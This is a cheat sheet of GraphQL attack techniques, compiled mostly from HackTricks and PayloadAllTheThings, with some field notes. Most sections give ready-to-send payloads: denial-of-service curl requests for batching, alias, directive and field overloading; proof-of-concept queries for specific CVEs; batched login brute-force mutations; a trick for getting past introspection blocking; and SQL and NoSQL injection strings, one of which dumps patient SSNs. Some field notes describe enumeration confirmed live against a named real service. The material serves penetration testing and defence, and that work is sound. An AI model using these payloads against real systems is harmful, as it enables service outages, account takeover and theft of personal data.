# GraphQL — Tips

69 tips, payloads and methodology notes.

## Authorization in GraphQL

Many GraphQL functions defined on the endpoint might only check the authentication of the requester but not authorization. Modifying query input variables could lead to sensitive account details [leaked](https://hackerone.com/reports/792927). Mutation could even lead to account takeover trying to modify other account data.

```javascript
{ "operationName":"updateProfile", "variables":{"username":INJECT,"data":INJECT}, "query":"mutation updateProfile($username: String!,...){updateProfile(username: $username,...){...}}" }
```

> Source: HackTricks

---

## Bypass authorization in GraphQL

[Chaining queries](https://s1n1st3r.gitbook.io/theb10g/graphql-query-authentication-bypass-vuln) together can bypass a weak authentication system. In the below example you can see that the operation is "forgotPassword" and that it should only execute the forgotPassword query associated with it. This can be bypassed by adding a query to the end, in this case we add "register" and a user variable for the system to register as a new user. <figure><img src="../../images/GraphQLAuthBypassMethod.PNG" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## Bypassing Rate Limits Using Aliases in GraphQL

… not account for the number of operations within each request. Given that aliases allow for the inclusion of multiple queries in a single HTTP request, they can circumvent such rate limiting measures. Consider the example provided below, which illustrates how aliased queries can be used to verify the validity of store discount codes. This method could sidestep rate limiting since it compiles several queries into one HTTP request, potentially allowing for the verification of numerous discount codes simultaneously.

```bash
# Example of a request utilizing aliased queries to check for valid discount codes query isValidDiscount($code: Int) { isvalidDiscount(code:$code){ valid } isValidDiscount2:isValidDiscount(code:$code){ valid } isValidDiscount3:isValidDiscount(code:$code){ valid } }
```

> Source: HackTricks

---

## CSRF in GraphQL

If you don't know what CSRF is read the following page: Out there you are going to be able to find several GraphQL endpoints **configured without CSRF tokens.** Note that GraphQL request are usually sent via POST requests using the Content-Type **`application/json`**.

```javascript
{"operationName":null,"variables":{},"query":"{\n user {\n firstName\n __typename\n }\n}\n"}
```

However, most GraphQL endpoints also support **`form-urlencoded` POST requests:**

```javascript
query=%7B%0A++user+%7B%0A++++firstName%0A++++__typename%0A++%7D%0A%7D%0A
```

Therefore, as CSRF requests like the previous ones are sent **without preflight requests**, it's possible to **perform** **changes** in the GraphQL abusing a CSRF. Cookies without an explicit `SameSite` attribute are generally treated as `SameSite=Lax`. Such cookies can accompany a cross-site request only when it is a top-level navigation using a safe method (most notably `GET`), so they are not sent with ordinary cross-site subresource requests. Some GraphQL servers also accept a **query request as a GET request**, and an implementation might fail to validate its CSRF token on that path. Also, abusing a …

> Source: HackTricks

---

## Multipart upload abuse (`Upload` scalar)

A lot of GraphQL stacks implement the **GraphQL multipart request specification** to support `Upload` scalars. From an offensive point of view, whenever you see `scalar Upload`, `multipart/form-data`, or mutations such as `uploadAvatar`, `createMediaItem`, or `import*`, you should test more than basic file validation: - **CSRF via multipart**: `multipart/form-data` is a **simple request**, so browsers can send upload mutations cross-origin **without preflight**. This is especially relevant when the application claims to accept only JSON elsewhere. - **Upload variable reuse**: GraphQL allows the same variable to be referenced multiple times. If the backend doesn't enforce single-use upload variables, reusing one file stream in several resolver arguments can trigger double reads, premature stream exhaustion, or server-side buffering/memory pressure. - **Orphan parts / excess files**: some multipart parsers buffer every received file before checking whether it is actually referenced in the `map` field. Sending large unused parts is therefore a good way to probe for disk/RAM exhaustion. Quick test for **variable reuse**: ```bash curl -X POST https://target/graphql \ -F …
```

> Source: HackTricks

---

## Cross-site WebSocket hijacking in GraphQL

Similar to CRSF vulnerabilities abusing graphQL it's also possible to perform a **Cross-site WebSocket hijacking to abuse an authentication with GraphQL with unprotected cookies** and make a user perform unexpected actions in GraphQL. For more information check:

> Source: HackTricks

---

## Defensive middleware (2024+)

| Project | Notes | |---|---| | **graphql-armor** | Node/TypeScript validation middleware published by Escape Tech. Implements plug-and-play limits for query depth, alias/field/directive counts, tokens and cost; compatible with Apollo Server, GraphQL Yoga/Envelop, Helix, etc. | Quick start:

```ts
import { protect } from '@escape.tech/graphql-armor'; import { applyMiddleware } from 'graphql-middleware'; const protectedSchema = applyMiddleware(schema, ...protect());
```

`graphql-armor` will now block overly deep, complex or directive-heavy queries, protecting against the CVEs above.

> Source: HackTricks

---

## **Array-based Query Batching**

**Array-based Query Batching** is a vulnerability where a GraphQL API allows batching multiple queries in a single request, enabling an attacker to send a large number of queries simultaneously. This can overwhelm the backend by executing all the batched queries in parallel, consuming excessive resources (CPU, memory, database connections) and potentially leading to a **Denial of Service (DoS)**. If no limit exists on the number of queries in a batch, an attacker can exploit this to degrade service availability.

```graphql
# Test provided by https://github.com/dolevf/graphql-cop curl -X POST -H "User-Agent: graphql-cop/1.13" \ -H "Content-Type: application/json" \ -d '[{"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}, {"query": "query cop { __typename }"}]' \ 'https://example.com/graphql'
```

In this example, 10 different queries are batched into one request, forcing the server to …

> Source: HackTricks

---

## **Directive Overloading Vulnerability**

**Directive Overloading** occurs when a GraphQL server permits queries with excessive, duplicated directives. This can overwhelm the server’s parser and executor, especially if the server repeatedly processes the same directive logic. Without proper validation or limits, an attacker can exploit this by crafting a query with numerous duplicate directives to trigger high computational or memory usage, leading to **Denial of Service (DoS)**.

```bash
# Test provided by https://github.com/dolevf/graphql-cop curl -X POST -H "User-Agent: graphql-cop/1.13" \ -H "Content-Type: application/json" \ -d '{"query": "query cop { __typename @aa@aa@aa@aa@aa@aa@aa@aa@aa@aa }", "operationName": "cop"}' \ 'https://example.com/graphql'
```

Note that in the previous example `@aa` is a custom directive that **might not be declared**. A common directive that usually exists is **`@include`**:

```bash
curl -X POST \ -H "Content-Type: application/json" \ -d '{"query": "query cop { __typename @include(if: true) @include(if: true) @include(if: true) @include(if: true) @include(if: true) }", "operationName": "cop"}' \ 'https://example.com/graphql'
```

You can also send an introspection query to discover all …

> Source: HackTricks

---

## **Field Duplication Vulnerability**

**Field Duplication** is a vulnerability where a GraphQL server permits queries with the same field repeated excessively. This forces the server to resolve the field redundantly for every instance, consuming significant resources (CPU, memory, and database calls). An attacker can craft queries with hundreds or thousands of repeated fields, causing high load and potentially leading to a **Denial of Service (DoS)**. ```bash # Test provided by https://github.com/dolevf/graphql-cop curl -X POST -H "User-Agent: graphql-cop/1.13" -H "Content-Type: application/json" \ …
```

> Source: HackTricks

---

## Alias Overloading

**Alias Overloading** is a GraphQL vulnerability where attackers overload a query with many aliases for the same field, causing the backend resolver to execute that field repeatedly. This can overwhelm server resources, leading to a **Denial of Service (DoS)**. For example, in the query below, the same field (`expensiveField`) is requested 1,000 times using aliases, forcing the backend to compute it 1,000 times, potentially exhausting CPU or memory: ```graphql # Test provided by https://github.com/dolevf/graphql-cop curl -X POST -H "Content-Type: application/json" \ -d '{"query": "{ alias0:__typename \nalias1:__typename \nalias2:__typename \nalias3:__typename \nalias4:__typename \nalias5:__typename \nalias6:__typename \nalias7:__typename \nalias8:__typename \nalias9:__typename \nalias10:__typename \nalias11:__typename \nalias12:__typename \nalias13:__typename \nalias14:__typename \nalias15:__typename \nalias16:__typename \nalias17:__typename \nalias18:__typename \nalias19:__typename \nalias20:__typename \nalias21:__typename \nalias22:__typename \nalias23:__typename \nalias24:__typename \nalias25:__typename \nalias26:__typename \nalias27:__typename \nalias28:__typename …
```

> Source: HackTricks

---

## GraphQL Without Introspection

More and more **graphql endpoints are disabling introspection**. However, the errors that graphql throws when an unexpected request is received are enough for tools like [**clairvoyance**](https://github.com/nikitastupin/clairvoyance) to recreate most part of the schema. Moreover, the Burp Suite extension [**GraphQuail**](https://github.com/forcesunseen/graphquail) extension **observes GraphQL API requests going through Burp** and **builds** an internal GraphQL **schema** with each new query it sees. It can also expose the schema for GraphiQL and Voyager. The extension returns a fake response when it receives an introspection query. As a result, GraphQuail shows all queries, arguments, and fields available for use within the API. For more info [**check this**](https://blog.forcesunseen.com/graphql-security-testing-without-a-schema). A nice **wordlist** to discover [**GraphQL entities can be found here**](https://github.com/Escape-Technologies/graphql-wordlist?).

> Source: HackTricks

---

## **Discovering Exposed GraphQL Structures**

When introspection is disabled, examining the website's source code for preloaded queries in JavaScript libraries is a useful strategy. These queries can be found using the `Sources` tab in developer tools, providing insights into the API's schema and revealing potentially **exposed sensitive queries**. The commands to search within the developer tools are:

```javascript
Inspect/Sources/"Search all files" file:* mutation file:* query
```

> Source: HackTricks

---

## Bypassing GraphQL introspection defences <a href="#bypassing-graphql-introspection-defences" id="bypassing-graphql-introspection-defences"></a>

To bypass restrictions on introspection queries in APIs, inserting a **special character after the `__schema` keyword** proves effective. This method exploits common developer oversights in regex patterns that aim to block introspection by focusing on the `__schema` keyword. By adding characters like **spaces, new lines, and commas**, which GraphQL ignores but might not be accounted for in regex, restrictions can be circumvented. For instance, an introspection query with a newline after `__schema` may bypass such defenses:

```bash
# Example with newline to bypass { "query": "query{__schema {queryType{name}}}" }
```

If unsuccessful, consider alternative request methods, such as **GET requests** or **POST with `x-www-form-urlencoded`**, since restrictions may apply only to POST requests.

> Source: HackTricks

---

## Error-based schema reconstruction & engine fingerprinting (InQL v6.1+)

When introspection is blocked, **InQL v6.1+** can now reconstruct the reachable schema purely from error feedback. The new *schema bruteforcer* batches candidate field/argument names from a configurable wordlist and sends them in multi-field operations to reduce HTTP chatter. Useful error patterns are then harvested automatically: - `Field 'bugs' not found on type 'inql'` confirms the existence of the parent type while discarding invalid field names. - `Argument 'contribution' is required` shows that an argument is mandatory and exposes its spelling. - Suggestion hints such as `Did you mean 'openPR'?` are fed back into the queue as validated candidates. - By intentionally sending values with the wrong primitive (e.g., integers for strings) the bruteforcer provokes type mismatch errors that leak the real type signature, including list/object wrappers like `[Episode!]`. The bruteforcer keeps recursing over any type that yields new fields, so a wordlist that mixes generic GraphQL names with app-specific guesses will eventually map large chunks of the schema without introspection. Runtime is limited mostly by rate limiting and candidate volume, so fine-tuning the InQL settings …

> Source: HackTricks

---

## Try WebSockets

As mentioned in [**this talk**](https://www.youtube.com/watch?v=tIo_t5uUK50), check if it might be possible to connect to graphQL via WebSockets as that might allow you to bypass a potential WAF and make the websocket communication leak the schema of the graphQL:

```javascript
ws = new WebSocket("wss://target/graphql", "graphql-ws") ws.onopen = function start(event) { var GQL_CALL = { extensions: {}, query: ` { __schema { _types { name } } }`, } var graphqlMsg = { type: "GQL.START", id: "1", payload: GQL_CALL, } ws.send(JSON.stringify(graphqlMsg)) }
```

> Source: HackTricks

---

## GraphQL and Security

GraphQL does not provide application authentication or authorization by itself; developers must enforce those controls in the surrounding application and in resolver logic. Without them, endpoints may expose sensitive information or operations to unauthenticated or unauthorized users.

> Source: HackTricks

---

## Basic Enumeration

GraphQL-over-HTTP servers must support `POST` and may support `GET`; mutations must not be executed through `GET`. Compliant servers support JSON request bodies, while some implementations additionally accept form or other simple content types. For state-changing operations, require `POST` with an appropriate JSON content type and deploy normal CSRF protections; rejecting simple content types can remove one common CSRF path but is not a complete CSRF defense.

> Source: HackTricks

---

## Introspection

To use introspection to discover schema information, query the `__schema` field. This field is available on the root type of all queries. ```bash query={__schema{types{name,fields{name}}}} ``` With this query you will find the name of all the types being used: .png>) ```bash query={__schema{types{name,fields{name,args{name,description,type{name,kind,ofType{name, kind}}}}}}} ``` With this query you can extract all the types, their fields, and their arguments (including argument types). This is useful for learning how to query the API. .png>) **Errors** Determine whether detailed **errors** are returned, because they can disclose useful schema and implementation information. ``` ?query={__schema} ?query={} ?query={thisdefinitelydoesnotexist} ``` .png>) **Enumerate Database Schema via Introspection** > [!TIP] > If introspection is enabled but the above query doesn't run, try removing the `onOperation`, `onFragment`, and `onField` directives from the query structure. ```bash #Full introspection query query IntrospectionQuery { __schema { queryType { name } mutationType { name } subscriptionType { name } types { ...FullType } directives { name description args { ...InputValue } …
```

> Source: HackTricks

---

## Batching brute-force in 1 API request

This information was take from [https://lab.wallarm.com/graphql-batching-attack/](https://lab.wallarm.com/graphql-batching-attack/).\ Authentication through GraphQL API with **simultaneously sending many queries with different credentials** to check it. It’s a classic brute force attack, but now it’s possible to send more than one login/password pair per HTTP request because of the GraphQL batching feature. This approach would trick external rate monitoring applications into thinking all is well and there is no brute-forcing bot trying to guess passwords. Below you can find the simplest demonstration of an application authentication request, with **3 different email/passwords pairs at a time**. Obviously it’s possible to send thousands in a single request in the same way: .png>) As we can see from the response screenshot, the first and the third requests returned _null_ and reflected the corresponding information in the _error_ section. The **second mutation had the correct authentication** data and the response has the correct authentication session token. (1).png>)

> Source: HackTricks

---

## Directive Overloading

As explained in [**one of the vulns described in this report**](https://www.landh.tech/blog/20240304-google-hack-50000/), a directive overloading implies to call of a directive even millions of times to make the server waste operations until it's possible to DoS it.

> Source: HackTricks

---

## Directory Brute Force Attacks and GraphQL

When looking for exposed GraphQL endpoints, include common paths in content-discovery scans. Practical GraphQL testing guides use paths and probes such as these: - `/graphql` - `/graphiql` - `/graphql.php` - `/graphql/console` - `/api` - `/api/graphql` - `/graphql/api` - `/graphql/graphql` Identifying open GraphQL instances allows for the examination of supported queries. This is crucial for understanding the data accessible through the endpoint. GraphQL's introspection system facilitates this by detailing the queries a schema supports. For more information on this, refer to the GraphQL documentation on introspection: [**GraphQL: A query language for APIs.**](https://graphql.org/learn/introspection/)

> Source: HackTricks

---

## Universal queries <a href="#universal-queries" id="universal-queries"></a>

To check if a URL is a GraphQL service, a **universal query**, `query{__typename}`, can be sent. If the response includes `{"data": {"__typename": "Query"}}`, it confirms the URL hosts a GraphQL endpoint. This method relies on GraphQL's `__typename` field, which reveals the type of the queried object.

```javascript
query{__typename}
```

> Source: HackTricks

---

## Mutations

**Mutations are used to make changes in the server-side.** In the **introspection** you can find the **declared** **mutations**. In the following image the "_MutationType_" is called "_Mutation_" and the "_Mutation_" object contains the names of the mutations (like "_addPerson_" in this case): .png>) Using the same persons-and-movies schema, a mutation to **create a new movie** in the database can look like the following example (where the mutation is called `addMovie`): ```javascript mutation { addMovie(name: "Jumanji: The Next Level", rating: "6.8/10", releaseYear: 2019) { movies { name rating } } } ``` **Note how both the values and type of data are indicated in the query.** Additionally, the database supports a **mutation** operation, named `addPerson`, which allows for the creation of **persons** along with their associations to existing **friends** and **movies**. It's crucial to note that the friends and movies must pre-exist in the database before linking them to the newly created person. ```javascript mutation { addPerson(name: "James Yoe", email: "jy@example.com", friends: [{name: "John Doe"}, {email: "jd@example.com"}], subscribedMovies: [{name: "Rocky"}, {name: …
```

> Source: HackTricks

---

## Querying

Now that we know which kind of information is saved inside the database, let's try to **extract some values**. In the introspection you can find **which object you can directly query for** (because you cannot query an object just because it exists). In the following image you can see that the "_queryType_" is called "_Query_" and that one of the fields of the "_Query_" object is "_flags_", which is also a type of object. Therefore you can query the flag object. Note that the type of the query "_flags_" is "_Flags_", and this object is defined as below: .png>) The `_Flags_` objects contain **name** and **value** fields, so you can request all flag names and values with:

```javascript
query={flags{name, value}}
```

If the **object to query** is a primitive type such as a string, as in the following example: .png>) You can query it directly with:

```javascript
query = { hiddenFlags }
```

In another example where there were 2 objects inside the "_Query_" type object: "_user_" and "_users_".\ If these objects don't need any argument to search, could **retrieve all the information from them** just **asking** for the data you want. In this example from Internet you could extract the …

> Source: HackTricks

---

## Searching

The examples in the searching and mutation sections use a **database** containing **persons** and **movies**. **Persons** are identified by their **email** and **name**; **movies** by their **name** and **rating**. **Persons** can be friends with each other and can have movies, representing relationships within the database. You can **search** persons **by** the **name** and get their emails: ```javascript { searchPerson(name: "John Doe") { email } } ``` You can **search** persons **by** the **name** and get their **subscribed** **films**: ```javascript { searchPerson(name: "John Doe") { email subscribedMovies { edges { node { name } } } } } ``` Note how its indicated to retrieve the `name` of the `subscribedMovies` of the person. You can also **search several objects at the same time**. In this case, a search 2 movies is done: ```javascript { searchPerson(subscribedMovies: [{name: "Inception"}, {name: "Rocky"}]) { name } }r ``` Or even **relations of several different objects using aliases**: ```javascript { johnsMovieList: searchPerson(name: "John Doe") { subscribedMovies { edges { node { name } } } } davidsMovieList: searchPerson(name: "David Smith") { subscribedMovies { edges …
```

> Source: HackTricks

---

## Incremental delivery abuse: `@defer` / `@stream`

Since 2023 most major servers (Apollo 4, GraphQL-Java 20+, HotChocolate 13) implemented the **incremental delivery** directives defined by the GraphQL-over-HTTP WG. Every deferred patch is sent as a **separate chunk**, so the total response size becomes *N + 1* (envelope + patches). A query that contains thousands of tiny deferred fields therefore produces a large response while costing the attacker only one request – a classical **amplification DoS** and a way to bypass body-size WAF rules that only inspect the first chunk. WG members themselves flagged the risk. Example payload generating 2 000 patches:

```graphql
query abuse { % for i in range(0,2000): f: __typename @defer % endfor }
```

Mitigation: disable `@defer/@stream` in production or enforce `max_patches`, cumulative `max_bytes` and execution time. Libraries like **graphql-armor** (see below) already enforce sensible defaults.

> Source: HackTricks

---

## GraphQL — Introduction

GraphQL is **highlighted** as an **efficient alternative** to REST API, offering a simplified approach for querying data from the backend. In contrast to REST, which often necessitates numerous requests across varied endpoints to gather data, GraphQL enables the fetching of all required information through a **single request**. This streamlining significantly **benefits developers** by diminishing the intricacy of their data fetching processes.

> Source: HackTricks

---

## Recent Vulnerabilities (2023-2025)

> The GraphQL ecosystem evolves very quickly; during the last two years several critical issues were disclosed in the most-used server libraries. When you find a GraphQL endpoint it is therefore worth fingerprinting the engine (see **graphw00f**) and checking the running version against the vulnerabilities below.

> Source: HackTricks

---

## CVE-2023-23684 – WPGraphQL SSRF to RCE chain

* Affected: WPGraphQL ≤ 1.14.5 (WordPress plugin). * Root cause: the `createMediaItem` mutation accepted attacker-controlled **`filePath` URLs**, allowing internal network access and file writes. * Impact: authenticated Editors/Authors could reach metadata endpoints or write PHP files for remote code execution.

> Source: HackTricks

---

## CVE-2024-40094 – `graphql-java` ENF depth/complexity bypass

* Affected: graphql-java < 19.11, 20.0-20.8, 21.0-21.4 * Root cause: **ExecutableNormalizedFields** were not considered by `MaxQueryDepth` / `MaxQueryComplexity` instrumentation. Recursive fragments therefore bypassed all limits. * Impact: unauthenticated DoS against Java stacks that embed graphql-java (Spring Boot, Netflix DGS, Atlassian products…).

```graphql
fragment A on Query { ...B } fragment B on Query { ...A } query { ...A }
```

> Source: HackTricks

---

## CVE-2024-47614 – `async-graphql` directive-overload DoS (Rust)

* Affected: async-graphql < **7.0.10** (Rust) * Root cause: no limit on **duplicated directives** (e.g. thousands of `@include`) which are expanded into an exponential number of execution nodes. * Impact: a single HTTP request can exhaust CPU/RAM and crash the service. * Fix/mitigation: upgrade ≥ 7.0.10 or call `SchemaBuilder.limit_directives()`; alternatively filter requests with a WAF rule such as `"@include.*@include.*@include"`.

```graphql
# PoC – repeat @include X times query overload { __typename @include(if:true) @include(if:true) @include(if:true) }
```

> Source: HackTricks

---

## CVE-2025-32031 – Apollo Gateway query-planner fragment fan-out DoS

* Affected: `@apollo/gateway` < **2.10.1** * Root cause: **deeply nested and heavily reused named fragments** can bypass internal query-planner optimizations, so the gateway spends most of its CPU time **planning** the request before it even reaches the subgraphs. * Impact: a small number of unauthenticated requests can make a **federated gateway** unresponsive even when resolver depth/complexity checks look fine on the subgraphs. * Testing hint: in black-box tests, watch for high latency / gateway CPU spikes with almost no corresponding subgraph traffic. The choke point is the planner, not the resolver.

```graphql
fragment F2 on Query { __typename } fragment F1 on Query { ...F2 ...F2 } fragment F0 on Query { ...F1 ...F1 } query { ...F0 }
```

> Source: HackTricks

---

## Graphql 404 not found can be an introspection only mask tria

Refinement of the HackTricks graphql page (network-services-pentesting/pentesting-web/graphql.md) method-variation guidance. Scenario observed in the wild: POST /graphql returned 404 {"message":"Not found"} only for a __schema introspection query, which looked like the endpoint blocked POST. Triangulation proved POST routed fine all along: (a) syntactically-broken query -> 400 with a genuine GraphQL Syntax Error location - proves the request reaches the GraphQL parser, not a proxy 404; (b) a real bound query {me{email}} -> 403 Forbidden from the resolver auth binder - proves execution works and auth is intact; (c) application/x-www-form-urlencoded body -> 400 "Invalid JSON in request body" - proves the JSON body parser is the HTTP layer in front. Conclusion pattern: when an external GraphQL probe yields a bare JSON {"message":"Not found"}, test all three before assuming method blocking, WAF, or a dead endpoint - the endpoint may simply mask introspection-over-POST while every other operation executes. Diagnostic is single-target observed (wisepops, 2026-11-04); generalization unproven - hypothesis tier. Do not treat an introspection mask alone as reportable; it is hardening trivia …

---

## Graphql hidden enum enumeration via near miss literals sugge

When introspection is disabled but the gateway validates INPUT literals strictly, enum values can still be enumerated: submit a near-miss literal of the right shape (same length + close characters, e.g. FRNCH for fr_*/en_US family) and the BAD_USER_INPUT response for enum misuse emits "Did you mean the enum value X or Y?" listing real enum values. Field-level analog already known (field-suggestion). Keep guesses few and paced (~2 rps) to stay audit-friendly. Confirmed live on api/studio-api.swapcard.com (2026-10-31): FRNCH returned fr_CA/fr_FR; en_US then accepted for CreateTicketTypeTranslationInput.language.

---

## GraphQL Injection

> GraphQL is a query language for APIs and a runtime for fulfilling those queries with existing data. A GraphQL service is created by defining types and fields on those types, then providing functions for each field on each type

> Source: PayloadAllTheThings

---

## Common GraphQL Endpoints

GraphQL endpoints are often exposed at predictable paths, most commonly: - `/graphql` - `/graphiql` (interactive IDE) You should always probe for both API and developer/debug interfaces.

```ps1
/v1/explorer /v1/graphiql /graph /graphql /graphql/console/ /graphql.php /graphiql /graphiql.php
```

For an extended wordlist, see [danielmiessler/SecLists/graphql.txt](https://github.com/danielmiessler/SecLists/blob/fe2aa9e7b04b98d94432320d09b5987f39a17de8/Discovery/Web-Content/graphql.txt).

> Source: PayloadAllTheThings

---

## Enumerate Database Schema via Introspection

The GraphQL specification includes special fields, such as `__schema` and `__type`, that allow clients to ask the server what types exist, what fields they expose, and how everything connects together. An introspection query is simply a request that leverages these special fields to retrieve that structural information. This is what allows interactive environments like GraphiQL or GraphQL Playground to provide auto-completion, inline documentation, and query validation. When a developer types a query, the tool is not guessing, it has already asked the server what is valid and what is not. A minimal example looks like this: ```js { "query": "{ __schema { types { name } } }" } ``` URL encoded query to dump the database schema. ```js …
```

> Source: PayloadAllTheThings

---

## Enumerate Database Schema via Suggestions

When you use an unknown keyword, the GraphQL backend will respond with a suggestion related to its schema.

```json
{ "message": "Cannot query field \"one\" on type \"Query\". Did you mean \"node\"?", }
```

You can also try to bruteforce known keywords, field and type names using wordlists such as [Escape-Technologies/graphql-wordlist](https://github.com/Escape-Technologies/graphql-wordlist) when the schema of a GraphQL API is not accessible.

> Source: PayloadAllTheThings

---

## Enumerate Types Definition

Enumerate the definition of interesting types using the following GraphQL query, replacing "User" with the chosen type

```javascript
{__type (name: "User") {name fields{name type{name kind ofType{name kind}}}}}
```

> Source: PayloadAllTheThings

---

## Enumerating Paths to a Target Type

When working with a GraphQL schema, especially after running an introspection query, it is not always obvious how a specific type can be accessed through queries. A given object (like `User`, `Admin`, or `Payment`) may be reachable through multiple entry points and nested relationships. - [dee-see/graphql-path-enum](https://gitlab.com/dee-see/graphql-path-enum) - Tool that lists the different ways of reaching a given type in a GraphQL schema. This tool takes the JSON output of an introspection query (which describes the full schema) and analyzes how types are connected. It then outputs different query paths that can be used to reach a specific target type. In practice, this means identifying all the possible ways a client could craft queries that eventually return that object, even if it is deeply nested or indirectly exposed. ```php graphql-path-enum -i ./test_data/h1_introspection.json -t Skill Found 27 ways to reach the "Skill" node from the "Query" node: - Query (assignable_teams) -> Team (audit_log_items) -> AuditLogItem (source_user) -> User (pentester_profile) -> PentesterProfile (skills) -> Skill - Query (checklist_check) -> ChecklistCheck (checklist) -> Checklist (team) …
```

> Source: PayloadAllTheThings

---

## Identify An Injection Point

> A server MUST accept POST requests, and MAY accept other HTTP methods, such as GET. - [GraphQL Over HTTP](https://graphql.github.io/graphql-over-http/draft/#sec-Request) - GET endpoint

```js
GET /graphql?query={yourQueryHere} GET /graphql?query={__schema{types{name}}} GET /graphiql?query={__schema{types{name}}} GET /graphql?query=query%20%7B%20user(id:%221%22)%20%7B%20id%20name%20%7D%20%7D
```

- POST endpoint

```js
POST /graphql/v1 HTTP/1.1 Host: example.com Content-Type: application/json { "query": "query { user { id name } }" }
```

Check if errors are visible.

```javascript
?query={__schema} ?query={} ?query={thisdefinitelydoesnotexist}
```

> Source: PayloadAllTheThings

---

## Injections

> SQL and NoSQL Injections are still possible since GraphQL is just a layer between the client and the database.

> Source: PayloadAllTheThings

---

## NOSQL Injection

Use `$regex` inside a `search` parameter.

```js
{ doctors( options: "{\"limit\": 1, \"patients.ssn\" :1}", search: "{ \"patients.ssn\": { \"$regex\": \".*\"}, \"lastName\":\"Admin\" }") { firstName lastName id patients{ssn} } }
```

> Source: PayloadAllTheThings

---

## SQL Injection

Send a single quote `'` inside a GraphQL parameter to trigger the SQL injection

```js
{ bacon(id: "1'") { id, type, price } }
```

Simple SQL injection inside a GraphQL field.

```powershell
query { user(name: "patt';SELECT 1;SELECT pg_sleep(30);--'") { id email } }
```

> Source: PayloadAllTheThings

---

## GraphQL Batching Attacks

Common scenario: - Password Brute-force Amplification Scenario - Rate Limit bypass - 2FA bypassing

> Source: PayloadAllTheThings

---

## JSON List Based Batching

> Query batching is a feature of GraphQL that allows multiple queries to be sent to the server in a single HTTP request. Instead of sending each query in a separate request, the client can send an array of queries in a single POST request to the GraphQL server. This reduces the number of HTTP requests and can improve the performance of the application. Query batching works by defining an array of operations in the request body. Each operation can have its own query, variables, and operation name. The server processes each operation in the array and returns an array of responses, one for each query in the batch.

```json
[ { "query":"..." },{ "query":"..." } ,{ "query":"..." } ,{ "query":"..." } ... ]
```

> Source: PayloadAllTheThings

---

## Query Name Based Batching

```json
{ "query": "query { qname: Query { field1 } qname1: Query { field1 } }" }
```

Send the same mutation several times using aliases

```js
mutation { login(pass: 1111, username: "bob") second: login(pass: 2222, username: "bob") third: login(pass: 3333, username: "bob") fourth: login(pass: 4444, username: "bob") }
```

> Source: PayloadAllTheThings

---

## Mutations

A mutation is an operation used to change data on the server (create, update, or delete something). Mutations work like function, you can use them to interact with the GraphQL endpoint.

```javascript
mutation{ signIn(login:"Admin", password:"secretp@ssw0rd"){ token } } mutation{ addUser(id:"1", name:"Dan Abramov", email:"dan@dan.com") { id name email } }
```

**Warning**: Mutations usually won't work with GET. [graphql/graphql-over-http, issue #123](https://github.com/graphql/graphql-over-http/issues/123)

> Source: PayloadAllTheThings

---

## Queries

GraphQL queries are used to request specific fields from a schema, and the structure of your query directly mirrors the JSON response you will receive. At its simplest, querying data means selecting a root field (like `user`, `posts`, or `teams`) and then specifying which subfields you want returned. Unlike REST, you never get extra data, everything must be explicitly requested.

> Source: PayloadAllTheThings

---

## Basic Query

The simplest query uses the shorthand syntax, where the `query` keyword is omitted. You just define the fields you want starting from the root object.

```js
{ user { id name } }
```

This tells the server to return the `id` and `name` fields from the user object. The response will follow the exact same structure. If needed, the full syntax can be used with the query keyword, but in most cases the shorthand is enough and commonly seen in real-world traffic.

```js
query { user { id name } }
```

> Source: PayloadAllTheThings

---

## Nested Queries

GraphQL allows deep traversal of relationships in a single request. Instead of chaining multiple API calls, you can explore linked objects directly.

```js
{ user(id: "1") { name posts { title comments { content } } } }
```

> Source: PayloadAllTheThings

---

## Query with Arguments

To retrieve specific data, arguments can be passed to fields. These behave like function parameters and are often used for IDs, filters, or search queries.

```js
{ user(id: "1") { name email } }
```

This allows precise targeting of objects and is a common entry point for testing access control issues or IDOR-style vulnerabilities.

> Source: PayloadAllTheThings

---

## GraphQL hidden-enum enumeration via near-miss literals (suggestion oracle on strict gateways)

When introspection is disabled but the gateway validates INPUT literals strictly, enum values can still be enumerated: submit a near-miss literal of the right shape (same length + close characters, e.g. FRNCH for fr_*/en_US family) and the BAD_USER_INPUT response for enum misuse emits "Did you mean the enum value X or Y?" listing real enum values. Field-level analog already known (field-suggestion). Keep guesses few and paced (~2 rps) to stay audit-friendly. Confirmed live on api/studio-api.swapcard.com (2026-10-31): FRNCH returned fr_CA/fr_FR; en_US then accepted for CreateTicketTypeTranslationInput.language.

---

## GraphQL Security Testing — Tools

- clairvoyance: clairvoyance -v -w ~/wordlists/graphql.txt -o schema.json -u https://target.com/graphql
- graphw00f: python3 ~/tools/graphw00f/main.py -d -f -t https://example.com
- kr scan: kr scan https://api.example.com -w ~/wordlists/routes-large.kite

---

## Tools

- [swisskyrepo/GraphQLmap](https://github.com/swisskyrepo/GraphQLmap) - Scripting engine to interact with a graphql endpoint for pentesting purposes
- [doyensec/graph-ql](https://github.com/doyensec/graph-ql/) - GraphQL Security Research Material
- [doyensec/inql](https://github.com/doyensec/inql) - A Burp Extension for GraphQL Security Testing
- [doyensec/GQLSpection](https://github.com/doyensec/GQLSpection) - GQLSpection - parses GraphQL introspection schema and generates possible queries
- [dee-see/graphql-path-enum](https://gitlab.com/dee-see/graphql-path-enum) - Lists the different ways of reaching a given type in a GraphQL schema
- [andev-software/graphql-ide](https://github.com/andev-software/graphql-ide) - An extensive IDE for exploring GraphQL API's
- [mchoji/clairvoyancex](https://github.com/mchoji/clairvoyancex) - Obtain GraphQL API schema despite disabled introspection
- [nicholasaleks/CrackQL](https://github.com/nicholasaleks/CrackQL) - A GraphQL password brute-force and fuzzing utility
- [nicholasaleks/graphql-threat-matrix](https://github.com/nicholasaleks/graphql-threat-matrix) - GraphQL threat framework used by security professionals to research security gaps in GraphQL implementations
- [dolevf/graphql-cop](https://github.com/dolevf/graphql-cop) - Security Auditor Utility for GraphQL APIs
- [dolevf/graphw00f](https://github.com/dolevf/graphw00f) - GraphQL Server Engine Fingerprinting utility
- [IvanGoncharov/graphql-voyager](https://github.com/IvanGoncharov/graphql-voyager) - Represent any GraphQL API as an interactive graph
- [Insomnia](https://insomnia.rest/) - Cross-platform HTTP and GraphQL Client

---

## Enumeration — Common GraphQL Endpoints

GraphQL endpoints are often exposed at predictable paths, most commonly:

- `/graphql`
- `/graphiql` (interactive IDE)

